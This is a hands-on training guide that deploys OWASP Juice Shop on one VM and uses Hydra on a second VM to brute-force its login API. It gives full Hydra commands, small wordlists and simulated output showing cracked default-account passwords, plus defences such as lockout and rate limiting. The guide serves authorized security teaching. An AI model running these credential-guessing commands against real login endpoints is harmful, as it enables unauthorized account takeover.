# Hydra – OWASP Juice Shop Authentication Security Lab
### Two-VM Practical Training Guide (Amazon Linux 2023)

> **Scope & Authorization Notice**
> This lab is for **authorized, isolated training environments only**. Hydra must only be pointed at VM1's OWASP Juice Shop instance, which is a purpose-built vulnerable training application. Do not run Hydra against any system you do not own or have explicit written permission to test. Place both VMs in a private subnet / security group that blocks public internet access.

---

## Lab Topology

| VM | Role | OS | Storage | Port |
|---|---|---|---|---|
| VM 1 | OWASP Juice Shop Server | Amazon Linux 2023 | 8 GB | 3000 |
| VM 2 | Hydra Training Machine | Amazon Linux 2023 | 8 GB | — |

Security Group Rule: Allow TCP 3000 **only** from VM 2's private IP and the trainer's IP.

---

# PART 1 — VM 1: OWASP Juice Shop Server

## 1.1 Docker Installation & Juice Shop Deployment Script

Save as `setup_vm1.sh` on VM 1 and run:

```bash
chmod +x setup_vm1.sh
sudo bash setup_vm1.sh
```

```bash
#!/bin/bash
# =========================================================
# VM1 - OWASP Juice Shop Deployment Script
# Amazon Linux 2023 | Docker | Port 3000
# Safe to re-run: removes any previous Juice Shop container
# before deploying a fresh one.
# =========================================================
set -e

echo "[0/5] Cleaning up any previous Juice Shop container..."
sudo docker stop juice-shop 2>/dev/null || true
sudo docker rm juice-shop 2>/dev/null || true

echo "[1/5] Updating system packages..."
sudo dnf update -y

echo "[2/5] Installing Docker..."
sudo dnf install -y docker

echo "[3/5] Starting and enabling Docker..."
sudo systemctl enable docker
sudo systemctl start docker
sudo usermod -aG docker ec2-user

echo "[4/5] Pulling and running the OWASP Juice Shop container..."
sudo docker pull bkimminich/juice-shop
sudo docker run -d \
  --name juice-shop \
  --restart unless-stopped \
  -p 3000:3000 \
  bkimminich/juice-shop

echo "[5/5] Waiting for the application to start..."
sleep 8

PRIVATE_IP=$(hostname -I | awk '{print $1}')
echo "=========================================================="
echo "Deployment complete."
echo "OWASP Juice Shop URL: http://${PRIVATE_IP}:3000"
echo "=========================================================="
```

## 1.2 Automatic URL Display

The script prints the access URL automatically at the end of deployment using the VM's private IP:

```
OWASP Juice Shop URL: http://172.31.x.x:3000
```

---

# PART 2 — VM 2: Hydra Training Machine
 
Format for every topic below: **Topic → Command → Purpose → Expected Output**
 
## 2.1 Hydra Installation (Build from Source)
 
Hydra is not in the default Amazon Linux 2023 repositories, so it is built from source.
 
**Command**
```bash
sudo dnf groupinstall -y "Development Tools" && sudo dnf install -y gcc make git openssl-devel libssh-devel ncurses-devel pcre-devel gtk3-devel && git clone https://github.com/vanhauser-thc/thc-hydra.git && cd thc-hydra && ./configure && make && sudo make install
```
**Purpose:** Install all build dependencies, then compile and install Hydra.
**Expected Output:**
```
make[1]: Leaving directory '/home/ec2-user/thc-hydra'
Installation complete.
```
 
---
 
## 2.2 Verify Hydra Installation
 
**Command**
```bash
hydra -h | head -5
```
**Purpose:** Confirm Hydra is installed and runnable.
**Expected Output:**
```
Hydra v9.5 (c) 2023 by van Hauser/THC & David Maciejak - for legal purposes only
Syntax: hydra [[[-l LOGIN|-L FILE] [-p PASS|-P FILE]] | [-C FILE]] ...
```
 
---
 
## 2.3 Create Wordlists (Target Juice Shop's Own Default Accounts)
 
Create the wordlist files manually with `nano` instead of a script, starting with one user first.
 
**Topic Name:** Create Username Wordlist (Start with One User)
**Command**
```bash
mkdir -p ~/wordlists && nano ~/wordlists/usernames.txt
```
**Purpose:** Open a new file in `nano` to type the first username.
**Content to type inside the file (first, just one user):**
```
basil@juice-sh.op
```
Save and exit: press `Ctrl+O`, then `Enter`, then `Ctrl+X`.
 
> You can reopen this file later with `nano ~/wordlists/usernames.txt` and add a second line, `admin@juice-sh.op`, the same way — one user per line.
 
---
 
**Topic Name:** Create Password Wordlist
**Command**
```bash
nano ~/wordlists/passwords.txt
```
**Purpose:** Open a new file in `nano` to type the candidate passwords.
**Content to type inside the file:**
```
admin123
password1
Summer2024!
Qwerty123
Test@123
```
Save and exit: press `Ctrl+O`, then `Enter`, then `Ctrl+X`.
 
---
 
**Topic Name:** View the Wordlists
**Command**
```bash
cat ~/wordlists/usernames.txt ~/wordlists/passwords.txt
```
**Purpose:** Confirm wordlist contents before running Hydra.
**Expected Output (after adding only `basil@juice-sh.op` so far):**
```
basil@juice-sh.op
admin123
password1
Summer2024!
Qwerty123
Test@123
```
 
---
 
## 2.4 Hydra Command-Line Options Overview
 
| Option | Meaning |
|---|---|
| `-l` | Single login name |
| `-L` | File containing list of login names |
| `-p` | Single password |
| `-P` | File containing list of passwords |
| `-t` | Number of parallel tasks (threads) |
| `-f` | Stop after first valid login/password pair is found |
| `-o` | Save found results to an output file |
| `-V` | Verbose mode — show each login attempt |
| `-s` | Specify a non-default port |
 
---
 
## 2.4.1 Understanding the `http-post-form` String
 
**Command**
```bash
http-post-form "/rest/user/login:{\"email\":\"^USER^\",\"password\":\"^PASS^\"}:F=Invalid email or password:H=Content-Type: application/json" -V
```
**Purpose:** Break down the module string Hydra uses to test Juice Shop's login API.
 
| Part | Value | Meaning |
|---|---|---|
| Module | `http-post-form` | Tells Hydra to send a POST request to test a login form/API |
| 1st field | `/rest/user/login` | The URL path the login request is sent to |
| 2nd field | `{"email":"^USER^","password":"^PASS^"}` | Request body (JSON). `^USER^` and `^PASS^` are placeholders Hydra replaces with each entry from the wordlists |
| 3rd field | `F=Invalid email or password` | Failure condition — if this text appears in the response, Hydra marks that attempt as wrong |
| 4th field | `H=Content-Type: application/json` | Extra HTTP header so the server reads the body as JSON |
| `-V` (outside the string) | Verbose mode | Shows every attempt live in the terminal instead of only the final result |
 
**Expected Output (simulated, verbose):**
```
[ATTEMPT] target 172.31.x.x - login "basil@juice-sh.op" - pass "admin123"
[ATTEMPT] target 172.31.x.x - login "basil@juice-sh.op" - pass "password1"
```
 
---
 
## 2.5 Username Wordlist Option
 
**Command**
```bash
hydra -L ~/wordlists/usernames.txt -p Test@123 <VM1-Private-IP> -s 3000 http-post-form "/rest/user/login:{\"email\":\"^USER^\",\"password\":\"^PASS^\"}:F=Invalid email or password:H=Content-Type: application/json" -V
```
**Purpose:** Test one known password against both `admin@juice-sh.op` and `basil@juice-sh.op`.
**Expected Output (simulated):**
```
[ATTEMPT] target 172.31.x.x - login "admin@juice-sh.op" - pass "Test@123"
[ATTEMPT] target 172.31.x.x - login "basil@juice-sh.op" - pass "Test@123"
```
 
---
 
## 2.6 Password Wordlist Option
 
**Command**
```bash
hydra -l basil@juice-sh.op -P ~/wordlists/passwords.txt <VM1-Private-IP> -s 3000 http-post-form "/rest/user/login:{\"email\":\"^USER^\",\"password\":\"^PASS^\"}:F=Invalid email or password:H=Content-Type: application/json" -V
```
**Purpose:** Test one known username (`basil@juice-sh.op`) against the full password list.
**Expected Output (simulated):**
```
[ATTEMPT] target 172.31.x.x - login "basil@juice-sh.op" - pass "admin123"
[ATTEMPT] target 172.31.x.x - login "basil@juice-sh.op" - pass "password1"
[ATTEMPT] target 172.31.x.x - login "basil@juice-sh.op" - pass "Summer2024!"
```
 
---
 
## 2.7 HTTP POST Authentication Testing (Full Combination)
 
**Command**
```bash
hydra -L ~/wordlists/usernames.txt -P ~/wordlists/passwords.txt <VM1-Private-IP> -s 3000 http-post-form "/rest/user/login:{\"email\":\"^USER^\",\"password\":\"^PASS^\"}:F=Invalid email or password:H=Content-Type: application/json"
```
**Purpose:** Test both usernames against every password using Juice Shop's login API endpoint.
**Expected Output (simulated):**
```
Hydra v9.5 starting at 2026-12-11
[DATA] attacking http-post-form://172.31.x.x:3000/rest/user/login
[3000][http-post-form] host: 172.31.x.x   login: admin@juice-sh.op   password: admin123
[3000][http-post-form] host: 172.31.x.x   login: basil@juice-sh.op   password: Test@123
2 of 2 targets successfully completed, 2 valid passwords found
```
 
> These two matches are **simulated for teaching purposes**. On a real Juice Shop install, run the attack and let Hydra tell you the actual result instead of assuming it in advance.
 
---
 
## 2.8 Parallel Tasks Option
 
**Command**
```bash
hydra -L ~/wordlists/usernames.txt -P ~/wordlists/passwords.txt -t 4 <VM1-Private-IP> -s 3000 http-post-form "/rest/user/login:{\"email\":\"^USER^\",\"password\":\"^PASS^\"}:F=Invalid email or password:H=Content-Type: application/json"
```
**Purpose:** Run 4 login attempts in parallel to speed up testing.
**Expected Output (simulated):**
```
[DATA] max 4 tasks per 1 server, overall 4 tasks
[3000][http-post-form] host: 172.31.x.x   login: admin@juice-sh.op   password: admin123
```
 
---
 
## 2.9 Stop-on-Success Condition
 
**Command**
```bash
hydra -L ~/wordlists/usernames.txt -P ~/wordlists/passwords.txt -f <VM1-Private-IP> -s 3000 http-post-form "/rest/user/login:{\"email\":\"^USER^\",\"password\":\"^PASS^\"}:F=Invalid email or password:H=Content-Type: application/json"
```
**Purpose:** Stop the entire attack as soon as one valid login/password pair is found, instead of testing all remaining combinations.
**Expected Output (simulated):**
```
[3000][http-post-form] host: 172.31.x.x   login: admin@juice-sh.op   password: admin123
1 of 2 targets successfully completed, 1 valid password found
Hydra finished at 2026-12-11 (stopped on first success)
```
 
---
 
## 2.10 Output File Option
 
**Command**
```bash
hydra -L ~/wordlists/usernames.txt -P ~/wordlists/passwords.txt -o ~/hydra_results.txt <VM1-Private-IP> -s 3000 http-post-form "/rest/user/login:{\"email\":\"^USER^\",\"password\":\"^PASS^\"}:F=Invalid email or password:H=Content-Type: application/json"
```
**Purpose:** Save discovered valid login pairs to a file for reporting.
**Expected Output:**
```
[3000][http-post-form] host: 172.31.x.x   login: admin@juice-sh.op   password: admin123
[3000][http-post-form] host: 172.31.x.x   login: basil@juice-sh.op   password: Test@123
Results saved to ~/hydra_results.txt
```
 
---
 
## 2.11 Display Saved Results
 
**Command**
```bash
cat ~/hydra_results.txt
```
**Purpose:** View previously saved Hydra findings.
**Expected Output:**
```
[3000][http-post-form] host: 172.31.x.x   login: admin@juice-sh.op   password: admin123
[3000][http-post-form] host: 172.31.x.x   login: basil@juice-sh.op   password: Test@123
```
 
---
 
## 2.12 Authentication Protection, Rate Limiting & Lockout Testing
 
| Topic Name | Technique | Purpose | Expected Result |
|---|---|---|---|
| Rate Limiting | Limit login attempts per IP per minute (e.g., Nginx `limit_req`, AWS WAF rate rule) | Slows down automated guessing | Hydra attempts start returning HTTP 429 after threshold |
| Account Lockout | Lock account after N failed attempts (e.g., 5) for a cooldown period | Stops further guessing on that account | Login attempts return "account locked" message even with correct password |
| CAPTCHA | Require CAPTCHA after repeated failures | Blocks fully automated tools like Hydra | Hydra attempts fail to parse CAPTCHA, attack stops progressing |
| Multi-Factor Authentication (MFA) | Require OTP/second factor after password check | Password alone is no longer enough to log in | Hydra may find the password but cannot complete login |
| Strong Password Policy | Enforce minimum length/complexity at registration | Reduces chance of weak passwords in the wordlist matching | Fewer or no matches found during the wordlist attack |
 
**Topic Name:** Test Lockout Behavior
**Command**
```bash
hydra -l admin@juice-sh.op -P ~/wordlists/passwords.txt <VM1-Private-IP> -s 3000 http-post-form "/rest/user/login:{\"email\":\"^USER^\",\"password\":\"^PASS^\"}:F=Invalid email or password:H=Content-Type: application/json" -V
```
**Purpose:** Demonstrate what students should see once lockout protection is enabled on the target app.
**Expected Output (simulated, with lockout enabled):**
```
[ATTEMPT] login "admin@juice-sh.op" - pass "admin123" ... failed
[ATTEMPT] login "admin@juice-sh.op" - pass "password1" ... failed
[ATTEMPT] login "admin@juice-sh.op" - pass "Summer2024!" ... account locked, try again later
0 valid passwords found (account locked after 3 attempts)
```
 
---
 
## 2.13 Lab Isolation & Ethics Checklist
 
- [ ] VM1 and VM2 are in a private subnet with no public internet exposure.
- [ ] Security group restricts port 3000 to VM2's IP and the trainer only.
- [ ] Students are informed this lab is for **authorized training use only**.
- [ ] Hydra is used **only** against the VM1 Juice Shop instance, never against external or production systems.
- [ ] Passwords shown for `admin@juice-sh.op` / `basil@juice-sh.op` are simulated teaching examples — students should let Hydra discover the real result on their own instance.
 
---
 
### End of Lab Document
 
